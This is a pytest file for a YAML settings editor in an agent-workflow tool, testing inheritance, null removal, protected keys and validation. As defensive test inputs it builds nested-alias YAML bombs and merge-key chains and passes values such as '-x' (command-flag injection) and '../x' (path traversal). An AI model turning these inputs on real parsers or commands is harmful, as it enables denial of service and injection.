    assert sorted(changed_lines(proposal.diff)) == ["+autonomy: {resolve_kinds: {new_kind: 1}}"]
    config_edit.save(path, proposal)
    assert load_config(path).autonomy["resolve_kinds"] == changed


def test_a_starter_is_named_as_the_inherited_source(sparse_repo, monkeypatch, tmp_path):
    _custom_starter(monkeypatch, tmp_path, "gates: {unit: {run: 'true'}}\nhitl:\n  remind_after_h: 5\n")
    path = _sparse(sparse_repo)
    path.write_text(path.read_text(encoding="utf-8") + "starter: custom\nhitl:\n  remind_after_h: 8\n", encoding="utf-8")
    remind = _fields(path)[("hitl", "remind_after_h")]
    assert (remind["value"], remind["inherited"], remind["inherited_source"]) == (8, 5, "starter:custom")


def test_a_pack_line_reports_what_it_overrides(sparse_repo):
    path = _sparse(sparse_repo)
    path.write_text(path.read_text(encoding="utf-8") + "defaults:\n  step_timeout_min: 45\n  gate_timeout_min: 90\n",
                    encoding="utf-8")
    fields = _fields(path)
    same, other = fields[("defaults", "step_timeout_min")], fields[("defaults", "gate_timeout_min")]
    assert (same["inherited"], same["inherited_source"]) == (45, "engine")   # the pack repeats the default
    assert (other["value"], other["inherited"]) == (90, 30)
    assert "inherited" not in fields[("defaults", "fix_attempts")]            # the pack does not state it
    assert "inherited_source" not in fields[("defaults", "fix_attempts")]


def test_the_fixture_pack_reports_the_engine_timeout(shipped):
    field = _fields(shipped)[("defaults", "step_timeout_min")]
    assert (field["value"], field["inherited"], field["inherited_source"]) == (45, 45, "engine")


def test_a_falsy_inherited_value_is_still_reported(sparse_repo):
    path = _sparse(sparse_repo)
    path.write_text(path.read_text(encoding="utf-8") + "preflight:\n  enabled: true\n", encoding="utf-8")
    field = _fields(path)[("preflight", "enabled")]
    assert field["inherited"] is False and field["inherited_source"] == "engine"


def test_a_map_reports_the_whole_inherited_map(sparse_repo):
    path = _sparse(sparse_repo)
    models = _fields(path)[("agents", "codex", "models")]["value"]
    path.write_text(path.read_text(encoding="utf-8").replace(
        "permission_mode: bypassPermissions", "permission_mode: bypassPermissions\n  codex:\n    models: "
        + json.dumps(models)), encoding="utf-8")
    assert _fields(path)[("agents", "codex", "models")]["inherited"] == models


def test_a_pack_that_owns_the_workflow_inherits_no_phase_knob(shipped):
    phase = _fields(shipped)[("phases", "build", "resolve")]
    assert phase["present"] and "inherited" not in phase and "inherited_source" not in phase


def test_a_user_overridden_field_carries_the_pack_value_without_the_user_file(sparse_repo):
    path = _sparse(sparse_repo)
    _user_file({"defaults": {"run_budget_usd": 9}, "hitl": {"remind_after_h": 2}})
    path.write_text(path.read_text(encoding="utf-8") + "hitl:\n  remind_after_h: 4\n", encoding="utf-8")
    fields = _fields(path)
    assert fields[("hitl", "remind_after_h")]["pack_value"] == 4            # the pack's line
    assert fields[("defaults", "run_budget_usd")]["pack_value"] == 25       # D14: the engine's, the pack is silent
    assert "pack_value" not in fields[("defaults", "step_timeout_min")]     # the user file does not set it


def test_pack_value_is_null_when_only_the_user_file_sets_the_key(sparse_repo):
    path = _sparse(sparse_repo)
    _user_file({"dashboard": {"board_refresh_s": 5}})                       # no engine default carries this key
    field = _fields(path)[("dashboard", "board_refresh_s")]
    assert (field["value"], field["present"], field["pack_value"]) == (5, False, None)


# --------------------------------------------------------------------------- a null change removes a pack line


def test_null_removes_a_line_that_repeats_the_default_and_keeps_comments(sparse_repo):
    path = _sparse(sparse_repo)
    path.write_text(path.read_text(encoding="utf-8") + "# run limits\ndefaults:\n  step_timeout_min: 45  # pinned\n"
                    "  fix_attempts: 5  # we retry more\n", encoding="utf-8")
    proposal = _sparse_form(path, (["defaults", "step_timeout_min"], None))
    assert not proposal.errors, proposal.errors
    assert changed_lines(proposal.diff) == ["-  step_timeout_min: 45  # pinned"]
    config_edit.save(path, proposal)
    text = path.read_text(encoding="utf-8")
    assert "# run limits" in text and "# we retry more" in text
    cfg = load_config(path)
    assert cfg.defaults.step_timeout_min == 45 and cfg.defaults.fix_attempts == 5   # the effective value is `inherited`


def test_null_on_a_changed_value_brings_the_default_back_and_drops_the_empty_block(sparse_repo):
    path = _sparse(sparse_repo)
    path.write_text(path.read_text(encoding="utf-8") + "defaults:\n  gate_timeout_min: 90\n", encoding="utf-8")
    config_edit.save(path, _sparse_form(path, (["defaults", "gate_timeout_min"], None)))
    assert "defaults" not in yaml.safe_load(path.read_text(encoding="utf-8"))
    assert load_config(path).defaults.gate_timeout_min == 30


def test_null_removes_a_whole_map(sparse_repo):
    path = _sparse(sparse_repo)
    models = _fields(path)[("agents", "codex", "models")]["value"]
    path.write_text(path.read_text(encoding="utf-8").replace(
        "permission_mode: bypassPermissions", "permission_mode: bypassPermissions\n  codex:\n    models: "
        + json.dumps(models)), encoding="utf-8")
    config_edit.save(path, _sparse_form(path, (["agents", "codex", "models"], None)))
    assert "codex" not in yaml.safe_load(path.read_text(encoding="utf-8"))["agents"]
    assert load_config(path).agents["codex"].models == models


def test_null_on_a_key_the_pack_does_not_state_is_refused(sparse_repo):
    path = _sparse(sparse_repo)
    with pytest.raises(EditError, match="^defaults.step_timeout_min is not in the pack; there is no line to remove$"):
        _sparse_form(path, (["defaults", "step_timeout_min"], None))


def test_null_with_nothing_below_is_refused(shipped):
    text = shipped.read_text(encoding="utf-8")
    with pytest.raises(EditError, match="^nothing below the pack sets phases.build.resolve; give it a value$"):
        form(shipped, (["phases", "build", "resolve"], None))             # the pack owns the workflow
    assert shipped.read_text(encoding="utf-8") == text


@pytest.mark.parametrize("key", [["version"], ["gate_sets", "verify"], ["guardrails", "forbidden_paths"],
                                 ["verify", "feature_map"], ["gate_sets", "lockfiles"]])
def test_null_on_a_protected_key_is_refused_first(shipped, key):
    text = shipped.read_text(encoding="utf-8")
    with pytest.raises(Refused, match="is not a setting this page can change"):
        form(shipped, (key, None))
    assert shipped.read_text(encoding="utf-8") == text


def test_verify_feature_map_is_protected_from_the_settings_page(shipped):
    text = shipped.read_text(encoding="utf-8")
    with pytest.raises(Refused, match="is not a setting this page can change"):
        form(shipped, (["verify", "feature_map"], "docs/feature-map.md"))
    assert shipped.read_text(encoding="utf-8") == text


def test_null_on_a_user_overridden_field_is_still_read_only(sparse_repo):
    path = _sparse(sparse_repo)
    _user_file({"hitl": {"remind_after_h": 2}})
    path.write_text(path.read_text(encoding="utf-8") + "hitl:\n  remind_after_h: 4\n", encoding="utf-8")
    with pytest.raises(Refused, match="user config"):
        _sparse_form(path, (["hitl", "remind_after_h"], None))


def test_null_on_an_aliased_value_is_refused_and_writes_nothing(sparse_repo):
    path = _sparse(sparse_repo)
    path.write_text(path.read_text(encoding="utf-8")
                    + "defaults:\n  step_timeout_min: &t 45\n  gate_timeout_min: *t\n", encoding="utf-8")
    text = path.read_text(encoding="utf-8")
    with pytest.raises(EditError, match="anchored"):
        _sparse_form(path, (["defaults", "step_timeout_min"], None))
    assert path.read_text(encoding="utf-8") == text


def test_an_optional_field_keeps_todays_null(shipped):
    # a null on an optional key keeps the old path: it is accepted, not the removal rule's 400
    proposal = form(shipped, (["phases", "verify", "model"], None))
    assert not proposal.errors


def test_a_null_preview_removes_exactly_the_pack_line(dash):
    data = payload(dash.get("/api/config")[2])
    change = {"base_sha256": data["sha256"], "changes": [{"key": ["defaults", "step_timeout_min"], "value": None}]}
    status, _, body = dash.post("/api/config/preview", change)
    preview = payload(body)
    assert status == 200 and preview["ok"]
    assert changed_lines(preview["diff"]) == ["-  step_timeout_min: 45"]
    change["changes"] = [{"key": ["version"], "value": None}]
    status, _, body = dash.post("/api/config/preview", change)
    assert status == 400 and "not a setting" in payload(body)["error"]


# --------------------------------------------------------------------------- the Issues section


def test_the_issues_section_edits_round_trip(sparse_repo):
    path = _sparse(sparse_repo)
    fields = _fields(path)
    assert fields[("issues", "in_progress_label")]["source"] == "engine"
    proposal = _sparse_form(path, (["issues", "in_progress_label"], ""), (["issues", "comment"], False),
                            (["issues", "epic_labels"], ["epic", "initiative"]))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    cfg = load_config(path)
    assert (cfg.issues.in_progress_label, cfg.issues.comment, cfg.issues.epic_labels) == ("", False, ("epic", "initiative"))


def test_the_issue_sync_fields_round_trip(sparse_repo):
    path = _sparse(sparse_repo)
    fields = _fields(path)
    assert (fields[("issues", "sync_label")]["value"], fields[("issues", "sync_label")]["source"]) == ("", "engine")
    assert fields[("issues", "lane_labels")]["value"] == {"bug": "bug", "agentflow:review-finding": "bug"}
    proposal = _sparse_form(path, (["issues", "sync_label"], "agentflow"), (["issues", "sync_lane"], "bug"),
                            (["issues", "lane_labels"], {"bug": "bug", "type: bug": "bug"}))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    cfg = load_config(path)
    assert (cfg.issues.sync_label, cfg.issues.sync_lane) == ("agentflow", "bug")
    assert cfg.issues.lane_labels == {"bug": "bug", "agentflow:review-finding": "bug", "type: bug": "bug"}  # maps merge


def test_a_star_sync_label_saves_and_validates(sparse_repo):
    path = _sparse(sparse_repo)
    proposal = _sparse_form(path, (["issues", "sync_label"], "*"))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    assert load_config(path).issues.sync_label == "*"


@pytest.mark.parametrize("key, value", [
    (["issues", "in_progress_label"], "a,b"),    # validate refuses it
    (["issues", "in_progress_label"], "two\nlines"),  # allow_empty keeps the newline check
    (["issues", "in_progress_label"], "x" * 501),      # and the length check
    (["issues", "comment"], "no"),               # the field's kind
    (["issues", "epic_labels"], "epic"),         # not a list
    (["issues", "sync_label"], "a,b"),           # validate refuses it
    (["issues", "sync_label"], "-x"),            # it would read as a gh flag
    (["issues", "sync_label"], "AgentFlow:In-Progress"),  # the in-progress label, compared without case
    (["issues", "sync_lane"], "nope"),           # not a lane
    (["issues", "lane_labels"], "bug"),          # not a map
])
def test_the_issues_section_refuses_bad_values(sparse_repo, key, value):
    path = _sparse(sparse_repo)
    try:
        proposal = _sparse_form(path, (key, value))
    except EditError:
        return
    assert proposal.errors


def test_gate_inputs_are_protected(shipped):
    _, sha = config_edit.read(shipped)
    old = 'floor:        {run: "true"}'
    assert old in SHIPPED
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(shipped, sha, text=SHIPPED.replace(old, 'floor:        {run: "true", inputs: ["api/**"]}', 1),
                            repo=REPO)


def test_gate_affected_and_gate_tier_are_protected(shipped):
    _, sha = config_edit.read(shipped)
    old = 'floor:        {run: "true"}'
    assert old in SHIPPED
    affected = 'floor:        {run: "true", affected: {run: "true {paths}", paths: ["**/*.py"]}}'
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(shipped, sha, text=SHIPPED.replace(old, affected, 1), repo=REPO)
    step = 'when: refine_round, gates: verify, fix_loop: true, commit: true, message: "Fix findings"}'
    assert SHIPPED.count(step) == 1
    tiered = step.replace("gates: verify,", "gates: verify, gate_tier: affected,")
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(shipped, sha, text=SHIPPED.replace(step, tiered, 1), repo=REPO)


def test_the_form_sets_how_many_done_cards_show(shipped):
    config_edit.save(shipped, form(shipped, (["dashboard", "done_shown"], 25)))
    assert load_config(shipped).dashboard["done_shown"] == 25
    with pytest.raises(config_edit.EditError):
        form(shipped, (["dashboard", "done_shown"], 0))


def test_the_form_sets_the_inbox_legacy_switch(shipped):
    config_edit.save(shipped, form(shipped, (["dashboard", "inbox_legacy"], True)))
    assert load_config(shipped).dashboard["inbox_legacy"] is True


def test_route_mode_is_a_form_field(shipped):
    shipped.write_text(SHIPPED + 'route: {mode: "off"}\n', encoding="utf-8")  # the python pack writes its workflow
    fields = {tuple(f["key"]): f for section in config_edit.form_fields(shipped)["sections"]
              for f in section["fields"]}
    assert fields[("route", "mode")]["options"] == ["off", "observe", "on"]
    proposal = form(shipped, (["route", "mode"], "observe"))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    assert load_config(shipped).route.mode == "observe"
    with pytest.raises(EditError):
        form(shipped, (["route", "mode"], "sometimes"))


def test_route_profiles_are_protected(shipped):
    assert "route.profiles" in config_edit._PROTECTED_KEYS and "route.lanes" in config_edit._PROTECTED_KEYS
    for key in (["route", "profiles", "S", "per_task_review"], ["route", "lanes"]):
        with pytest.raises(Refused):  # the form has no field for it
            form(shipped, (key, False))
    _, sha = config_edit.read(shipped)
    for added in ("route: {profiles: {S: {per_task_review: false}}}\n", "route: {lanes: [feature, bug]}\n"):
        with pytest.raises(Refused, match="protected"):
            config_edit.propose(shipped, sha, text=SHIPPED + added, repo=REPO)


def test_the_form_sets_the_parallel_keys(shipped):
    fields = {tuple(f["key"]): f for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]}
    assert fields[("parallel", "max_subagents")]["kind"] == "int" and fields[("parallel", "max_subagents")]["min"] == 1
    assert fields[("parallel", "max_subagents")]["max"] == 6
    assert fields[("parallel", "serial_paths")]["kind"] == "list"
    assert fields[("parallel", "risk_veto")]["kind"] == "bool"
    proposal = form(shipped, (["parallel", "max_subagents"], 3), (["parallel", "serial_paths"], ["**/migrations/**", "uv.lock"]),
                    (["parallel", "risk_veto"], False))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    cfg = load_config(shipped)
    assert cfg.parallel.max_subagents == 3 and cfg.parallel.serial_paths == ["**/migrations/**", "uv.lock"]
    assert cfg.parallel.risk_veto is False
    for bad in (0, 7, True, "3"):
        with pytest.raises(EditError):
            form(shipped, (["parallel", "max_subagents"], bad))
    with pytest.raises(EditError):
        form(shipped, (["parallel", "serial_paths"], "uv.lock"))


def test_the_form_sets_the_slot_keys(shipped):
    fields = {tuple(f["key"]): f for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]}
    assert fields[("slots", "count")]["kind"] == "int"
    assert (fields[("slots", "count")]["min"], fields[("slots", "count")]["max"]) == (1, 16)
    assert fields[("queue", "human_slot")]["kind"] == "int"
    assert (fields[("queue", "human_slot")]["min"], fields[("queue", "human_slot")]["max"]) == (0, 16)
    proposal = form(shipped, (["slots", "count"], 3), (["queue", "human_slot"], 0))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    cfg = load_config(shipped)
    assert cfg.slots.count == 3 and cfg.queue.human_slot == 0
    for bad in (0, 17, True, "3"):
        with pytest.raises(EditError):
            form(shipped, (["slots", "count"], bad))


def test_the_wave_skill_and_review_keys_are_protected(shipped):
    assert "skills" in config_edit._PROTECTED_KEYS and "route.profiles" in config_edit._PROTECTED_KEYS
    for key, value in ((["skills", "map", "build_wave"], "agentflow-build"),
                       (["route", "profiles", "L", "wave_review"], False)):
        with pytest.raises(Refused):  # the form has no field for either
            form(shipped, (key, value))
    _, sha = config_edit.read(shipped)
    for added in ("skills: {map: {build_wave: agentflow-build}}\n",
                  "route: {profiles: {L: {wave_review: false}}}\n"):
        with pytest.raises(Refused, match="protected"):
            config_edit.propose(shipped, sha, text=SHIPPED + added, repo=REPO)


def test_the_form_sets_the_claude_cache_keys(shipped):
    for key, value in ((["agents", "claude", "cache_ttl"], "1h"), (["agents", "claude", "lean"], False),
                       (["agents", "claude", "user_settings"], True)):
        config_edit.save(shipped, form(shipped, (key, value)))
    spec = load_config(shipped).agents["claude"]
    assert (spec.cache_ttl, spec.lean, spec.user_settings) == ("1h", False, True)
    with pytest.raises(EditError):
        form(shipped, (["agents", "claude", "cache_ttl"], "10m"))


def test_read_only_roles_and_idle_are_editable(shipped):
    fields = {tuple(f["key"]): f for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]}
    assert fields[("agents", "claude", "read_only_roles")]["kind"] == "list"
    idle = fields[("watchdog", "read_only_idle_min")]
    assert idle["kind"] == "number" and idle["min"] == 0 and idle["max"] == 1440
    text = shipped.read_text(encoding="utf-8")
    config_edit.save(shipped, form(shipped, (["agents", "claude", "read_only_roles"], ["review", "debug"]),
                                   (["watchdog", "read_only_idle_min"], 3)))
    cfg = load_config(shipped)
    assert cfg.agents["claude"].read_only_roles == ("review", "debug") and cfg.watchdog.read_only_idle_min == 3
    after = shipped.read_text(encoding="utf-8")
    assert sum(1 for line in after.splitlines() if "#" in line) >= sum(1 for line in text.splitlines() if "#" in line)
    for bad in (-1, 1441):
        with pytest.raises(EditError):
            form(shipped, (["watchdog", "read_only_idle_min"], bad))


def test_the_codex_section_has_no_claude_cache_fields(shipped):
    keys = {tuple(f["key"]) for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]}
    assert ("agents", "claude", "lean") in keys and ("agents", "codex", "lean") not in keys
    assert ("agents", "claude", "read_only_roles") in keys and ("agents", "codex", "read_only_roles") in keys
    assert config_edit.AGENT_FREE_KEYS[-7:] == ("cache_ttl", "lean", "user_settings", "read_only_roles",
                                                "max_turns_by_role", "session_budget_usd", "bash_output_chars")
    for key in ("max_turns_by_role", "session_budget_usd", "bash_output_chars"):
        assert ("agents", "claude", key) in keys and ("agents", "codex", key) not in keys


def test_cap_fields_are_editable(shipped):
    fields = {tuple(f["key"]): f for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]}
    assert fields[("agents", "claude", "max_turns_by_role")]["value_kind"] == "int"
    assert fields[("agents", "claude", "session_budget_usd")]["value_kind"] == "number"
    assert fields[("agents", "claude", "bash_output_chars")]["max"] == 1000000
    text = shipped.read_text(encoding="utf-8")
    config_edit.save(shipped, form(shipped, (["agents", "claude", "max_turns_by_role"], {"review": 45, "plan": 60, "build": 70,
                                                                                         "debug": 60, "mechanical": 0}),
                                   (["agents", "claude", "session_budget_usd"], {"review": 4, "plan": 10, "build": 7.5, "debug": 10}),
                                   (["agents", "claude", "bash_output_chars"], 20000)))
    spec = load_config(shipped).agents["claude"]
    assert spec.max_turns_by_role["build"] == 70 and spec.max_turns_by_role["mechanical"] == 0
    assert spec.session_budget_usd["build"] == 7.5 and spec.bash_output_chars == 20000
    after = shipped.read_text(encoding="utf-8")
    assert sum(1 for line in after.splitlines() if "#" in line) >= sum(1 for line in text.splitlines() if "#" in line)
    with pytest.raises(EditError):  # what the page sent before it learned `number` maps: text, which the server refuses
        form(shipped, (["agents", "claude", "session_budget_usd"], {"build": "7.5"}))
    with pytest.raises(EditError):
        form(shipped, (["agents", "claude", "max_turns_by_role"], {"build": -1}))
    with pytest.raises(EditError):
        form(shipped, (["agents", "claude", "session_budget_usd"], {"build": -1}))
    with pytest.raises(EditError):
        form(shipped, (["agents", "claude", "bash_output_chars"], 2000001))
    for key, value in ((["agents", "claude", "session_budget_usd"], {"build": 10 ** 400}),
                       (["agents", "claude", "session_budget_usd"], {"build": True}),
                       (["agents", "claude", "bash_output_chars"], True)):
        try:  # refused, by the form's check or as a config that does not load: never a crash of the page's request
            refused = bool(form(shipped, (key, value)).errors)
        except EditError:
            refused = True
        assert refused, (key, value)
    with pytest.raises(Refused):  # a step's own turn cap is in the workflow, which the page does not edit
        form(shipped, (["phases", "build", "steps", "0", "max_turns"], 20))
    with pytest.raises(Refused):  # ... and so is its `carry`
        form(shipped, (["phases", "build", "steps", "0", "carry"], {"max_tasks": 4}))


def test_context_run_brief_and_gate_lines_editable(shipped):
    fields = {tuple(f["key"]): f for s in config_edit.form_fields(shipped)["sections"] for f in s["fields"]}
    assert fields[("context", "run_brief")]["kind"] == "bool"
    assert fields[("context", "resume_gate_lines")]["min"] == 10 and fields[("context", "resume_gate_lines")]["max"] == 1000
    text = shipped.read_text(encoding="utf-8")
    config_edit.save(shipped, form(shipped, (["context", "run_brief"], False), (["context", "resume_gate_lines"], 120)))
    cfg = load_config(shipped)
    assert cfg.context.run_brief is False and cfg.context.resume_gate_lines == 120
    after = shipped.read_text(encoding="utf-8")
    assert sum(1 for line in after.splitlines() if "#" in line) >= sum(1 for line in text.splitlines() if "#" in line)
    with pytest.raises(EditError):
        form(shipped, (["context", "resume_gate_lines"], 5))


def test_agent_rules_is_protected(shipped):
    with pytest.raises(Refused):  # the form has no field for it
        form(shipped, (["project", "agent_rules"], ["AGENTS.md"]))
    _, sha = config_edit.read(shipped)
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(shipped, sha, text=SHIPPED.replace("project:\n", "project:\n  agent_rules: [AGENTS.md]\n", 1), repo=REPO)


def test_the_settings_form_has_the_park_keys(shipped):
    from agentflow import hitl

    fields = _fields(shipped)
    park = fields[("hitl", "park_independent")]
    assert (park["label"], park["kind"]) == ("Park a stopped task and go on", "bool")
    kinds = fields[("hitl", "park_kinds")]
    assert (kinds["label"], kinds["kind"]) == ("Stops that park a task", "list")
    proposal = form(shipped, (["hitl", "park_kinds"], ["blocked", "gate_failed"]), (["hitl", "park_independent"], False))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    saved = load_config(shipped).hitl
    assert saved["park_kinds"] == ["blocked", "gate_failed"] and saved["park_independent"] is False
    again = _fields(shipped)
    assert again[("hitl", "park_kinds")]["value"] == ["blocked", "gate_failed"]
    assert again[("hitl", "park_independent")]["value"] is False
    assert set(hitl.PARKABLE) >= {"blocked", "gate_failed"}


def test_the_settings_form_has_the_digest_key(shipped):
    field = _fields(shipped)[("hitl", "digest")]
    assert (field["label"], field["kind"]) == ("One digest line instead of a notification per stop", "bool")
    assert field["value"] is False
    proposal = form(shipped, (["hitl", "digest"], True))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    assert load_config(shipped).hitl["digest"] is True
    assert _fields(shipped)[("hitl", "digest")]["value"] is True


# --------------------------------------------------------------------------- the vuln block


def test_the_vuln_fields_round_trip(sparse_repo):
    path = _sparse(sparse_repo)
    with path.open("a", encoding="utf-8") as handle:  # `vuln.sync` needs a probe, and `vuln.probe` is protected
        handle.write("vuln:\n  probe: unit\n")
    fields = _fields(path)
    for key in ("min_severity", "sync", "batch", "dependency_files"):
        assert fields[("vuln", key)]["source"] == "engine"
    assert [fields[("vuln", k)]["value"] for k in ("min_severity", "sync", "batch")] == ["low", False, True]
    proposal = _sparse_form(path, (["vuln", "min_severity"], "high"), (["vuln", "sync"], True), (["vuln", "batch"], False),
                            (["vuln", "dependency_files"], ["**/go.mod", "**/go.sum"]))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    v = load_config(path).vuln
    assert (v.min_severity, v.sync, v.batch, v.dependency_files) == ("high", True, False, ("**/go.mod", "**/go.sum"))
    assert _fields(path)[("vuln", "min_severity")]["source"] == "project"
    again = _sparse_form(path, (["vuln", "min_severity"], "critical"))
    assert not again.errors, again.errors
    config_edit.save(path, again)
    assert load_config(path).vuln.min_severity == "critical"


def test_turning_vuln_sync_on_without_a_probe_is_refused(sparse_repo):
    proposal = _sparse_form(_sparse(sparse_repo), (["vuln", "sync"], True))
    assert [(i.path, i.message.split(";")[0]) for i in proposal.errors] == [  # the settings to add follow the `;`
        ("vuln.sync", "is on, but the Backlog cannot start an alert without a vuln.probe gate")]


@pytest.mark.parametrize("key, value", [
    (["vuln", "min_severity"], "urgent"), (["vuln", "sync"], "yes"), (["vuln", "dependency_files"], "**/go.mod"),
    (["vuln", "dependency_files"], [""]),
])
def test_the_vuln_fields_refuse_bad_values(sparse_repo, key, value):
    path = _sparse(sparse_repo)
    try:
        proposal = _sparse_form(path, (key, value))
    except EditError:
        return
    assert proposal.errors


def test_vuln_source_probe_and_forbid_are_protected(shipped):
    for key in ("vuln.source", "vuln.probe", "vuln.forbid", "vuln.transitive_pin", "vuln.major_path"):
        assert key in config_edit._PROTECTED_KEYS and tuple(key.split(".")) in _rows(config_edit.form_fields(shipped))
    _, sha = config_edit.read(shipped)
    for key, value in ((["vuln", "source"], ""), (["vuln", "probe"], "floor"), (["vuln", "forbid"], ["x"]), (["vuln", "transitive_pin"], "off"), (["vuln", "major_path"], "full")):
        with pytest.raises(Refused):  # the form has no field for it
            form(shipped, (key, value))
    for added in ("vuln: {source: ''}\n", "vuln: {probe: floor}\n", "vuln: {forbid: [x]}\n", "vuln: {transitive_pin: 'off'}\n", "vuln: {major_path: full}\n"):
        with pytest.raises(Refused, match="protected"):
            config_edit.propose(shipped, sha, text=SHIPPED + added, repo=REPO)


# --------------------------------------------------------------------------- backlog.ignore_specs


def test_the_form_saves_backlog_ignore_specs_as_a_list(sparse_repo):
    path = _sparse(sparse_repo)
    assert _fields(path)[("backlog", "ignore_specs")]["value"] in ([], None)
    proposal = _sparse_form(path, (["backlog", "ignore_specs"], ["README.md", "*/index.md"]))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    assert load_config(path).backlog.ignore_specs == ("README.md", "*/index.md")
    assert _fields(path)[("backlog", "ignore_specs")]["source"] == "project"


@pytest.mark.parametrize("value", ["README.md", [""], ["a\nb"], [3]])
def test_the_form_refuses_backlog_ignore_specs_that_is_not_a_list_of_texts(sparse_repo, value):
    with pytest.raises(EditError):
        _sparse_form(_sparse(sparse_repo), (["backlog", "ignore_specs"], value))


def test_yaml_text_with_a_bad_backlog_ignore_specs_is_a_validate_error(sparse_repo):
    path = _sparse(sparse_repo)
    _, sha = config_edit.read(path)
    text = path.read_text(encoding="utf-8") + "backlog:\n  ignore_specs: ['../x']\n"
    proposal = config_edit.propose(path, sha, text=text, repo=path.parents[1])
    assert [(i.level, i.path) for i in proposal.errors] == [("error", "backlog.ignore_specs[0]")]


def test_the_settings_form_saves_the_claim_keys(sparse_repo):
    path = _sparse(sparse_repo)
    fields = _fields(path)
    assert fields[("backlog", "claims")]["kind"] == "bool"
    assert fields[("backlog", "claim_ref")]["kind"] == "enum"
    assert fields[("backlog", "claim_ref")]["options"] == ["refs", "branch"]
    assert fields[("backlog", "claim_stale_h")]["kind"] == "int"
    assert (fields[("backlog", "claim_stale_h")]["min"], fields[("backlog", "claim_stale_h")]["max"]) == (1, 720)
    assert (fields[("backlog", "claims")]["value"], fields[("backlog", "claim_ref")]["value"],
            fields[("backlog", "claim_stale_h")]["value"]) == (True, "refs", 24)
    proposal = _sparse_form(path, (["backlog", "claims"], False), (["backlog", "claim_ref"], "branch"),
                            (["backlog", "claim_stale_h"], 48))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    policy = load_config(path).backlog
    assert (policy.claims, policy.claim_ref, policy.claim_stale_h) == (False, "branch", 48)
    assert _fields(path)[("backlog", "claim_ref")]["source"] == "project"


@pytest.mark.parametrize("key, value", [("claim_ref", "tag"), ("claim_stale_h", 0), ("claim_stale_h", 721), ("claims", "yes")])
def test_the_settings_form_refuses_a_bad_claim_value(sparse_repo, key, value):
    with pytest.raises(EditError):
        _sparse_form(_sparse(sparse_repo), (["backlog", key], value))


def _mapping_bomb() -> str:
    """Nine anchored mappings, each holding nine references to the one before: 9**9 values once expanded. Mappings,
    because the Settings page's walks (`leaf_keys`, the line comments) follow mappings."""
    keys = [f"k{n}" for n in range(9)]
    lines = ["b0: &b0 {" + ", ".join(f"{k}: x" for k in keys) + "}"]
    lines += [f"b{i}: &b{i} {{" + ", ".join(f"{k}: *b{i - 1}" for k in keys) + "}" for i in range(1, 9)]
    return "\n".join(lines) + "\n"


def test_the_settings_page_refuses_a_pack_of_nested_aliases_quickly(shipped):
    import time

    shipped.write_text(SHIPPED + _mapping_bomb(), encoding="utf-8")
    started = time.monotonic()
    assert "nested aliases" in config_edit.form_fields(shipped)["load_error"]
    with pytest.raises(EditError, match="nested aliases"):
        form(shipped, (["defaults", "step_timeout_min"], 60))
    assert time.monotonic() - started < 2


def test_a_yaml_tab_text_of_nested_aliases_is_refused_quickly(shipped):
    import time

    _, sha = config_edit.read(shipped)
    started = time.monotonic()
    proposal = config_edit.propose(shipped, sha, text=SHIPPED + _mapping_bomb(), repo=REPO)
    assert time.monotonic() - started < 2
    assert any("nested aliases" in issue.message for issue in proposal.errors)


def test_a_yaml_tab_edit_of_a_pack_whose_protected_key_holds_a_bomb_is_refused_quickly(shipped):
    """Both the file on disk and the new text hold the same 9**10-value bomb under a protected key: the check must
    refuse the text before it compares the two, value by value."""
    import time

    lines = ["a0: &a0 [x, x, x, x, x, x, x, x, x]"]
    lines += [f"a{i}: &a{i} [{', '.join([f'*a{i - 1}'] * 9)}]" for i in range(1, 10)]
    bomb = SHIPPED + "\n".join(lines) + "\nworkspace: *a9\n"
    shipped.write_text(bomb, encoding="utf-8")
    _, sha = config_edit.read(shipped)
    started = time.monotonic()
    proposal = config_edit.propose(shipped, sha, text=bomb.replace("step_timeout_min: 45", "step_timeout_min: 60"),
                                   repo=REPO)
    assert time.monotonic() - started < 2
    assert any("nested aliases" in issue.message for issue in proposal.errors)


def test_a_yaml_tab_text_over_the_byte_cap_is_refused(shipped):
    from agentflow import layers

    _, sha = config_edit.read(shipped)
    with pytest.raises(EditError, match=f"at most {layers.MAX_CONFIG_BYTES} bytes"):
        config_edit.propose(shipped, sha, text=SHIPPED + "#" * layers.MAX_CONFIG_BYTES, repo=REPO)


def test_the_settings_page_refuses_a_merge_key_chain_quickly(shipped):
    import time

    from test_layers import merge_chain

    chain = merge_chain(64 * 1024)
    _, sha = config_edit.read(shipped)
    started = time.monotonic()
    proposal = config_edit.propose(shipped, sha, text=SHIPPED + chain, repo=REPO)
    assert any("merge keys" in issue.message for issue in proposal.errors)
    shipped.write_text(SHIPPED + chain, encoding="utf-8")
    assert "merge keys" in config_edit.form_fields(shipped)["load_error"]
    assert time.monotonic() - started < 3


# --------------------------------------------------------------------------- the user file: Your settings


def _user_fields(path: Path | None = None) -> dict:
    return {tuple(f["key"]): f for s in config_edit.user_form_fields(path)["sections"] for f in s["fields"]}


def _user_propose(*changes, packs=(), path: Path | None = None) -> config_edit.Proposal:
    from agentflow import layers

    _, sha, _ = config_edit.read_user(path or layers.user_config_path())
    return config_edit.propose_user(sha, [{"key": k, "value": v} for k, v in changes], packs, path)


def _user_save(*changes, packs=(), path: Path | None = None) -> str:
    proposal = _user_propose(*changes, packs=packs, path=path)
    assert not proposal.errors, proposal.errors
    return config_edit.save_user(proposal, path)


